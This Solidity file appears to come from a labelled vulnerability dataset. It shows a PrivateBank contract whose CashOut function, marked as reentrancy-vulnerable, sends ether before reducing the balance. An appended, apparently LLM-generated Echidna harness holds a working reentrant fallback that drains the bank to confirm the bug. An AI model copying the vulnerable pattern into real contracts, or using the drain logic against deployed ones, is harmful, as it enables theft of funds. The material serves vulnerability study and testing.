/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 38
 */

pragma solidity ^0.4.19;

contract PrivateBank
{
    mapping (address => uint) public balances;
    
    uint public MinDeposit = 1 ether;
    
    Log TransferLog;
    
    function PrivateBank(address _log)
    {
        TransferLog = Log(_log);
    }
    
    function Deposit()
    public
    payable
    {
        if(msg.value >= MinDeposit)
        {
            balances[msg.sender]+=msg.value;
            TransferLog.AddMessage(msg.sender,msg.value,"Deposit");
        }
    }
    
    function CashOut(uint _am)
    {
        if(_am<=balances[msg.sender])
        {            
            // <yes> <report> REENTRANCY
            if(msg.sender.call.value(_am)())
            {
                balances[msg.sender]-=_am;
                TransferLog.AddMessage(msg.sender,_am,"CashOut");
            }
        }
    }
    
    function() public payable{}    
    
}

contract Log 
{
   
    struct Message
    {
        address Sender;
        string  Data;
        uint Val;
        uint  Time;
    }
    
    Message[] public History;
    
    Message LastMsg;
    
    function AddMessage(address _adr,uint _val,string _data)
    public
    {
        LastMsg.Sender = _adr;
        LastMsg.Time = now;
        LastMsg.Val = _val;
        LastMsg.Data = _data;
        History.push(LastMsg);
    }
}

// ===== AUTO-GENERATED ECHIDNA HARNESS (LLM) =====
pragma solidity ^0.4.19;

contract EchidnaHarness {
    PrivateBank public bank;
    uint256 public deposited;
    uint256 public withdrawn;

    function EchidnaHarness() public payable {
        Log log = new Log();
        bank = new PrivateBank(address(log));
        bank.Deposit.value(1 ether)();  // attacker deposits 1 ETH
        deposited = 1 ether;
    }

    function attack() public {
        bank.CashOut(1 ether);
        // an honest depositor can never withdraw more than it deposited
        assert(withdrawn <= deposited);   // assertion fails => reentrancy CONFIRMED
    }

    function() public payable {
        withdrawn += msg.value;
        if (address(bank).balance >= 1 ether) {
            bank.CashOut(1 ether); // re-enter before balance is decremented
        }
    }
}
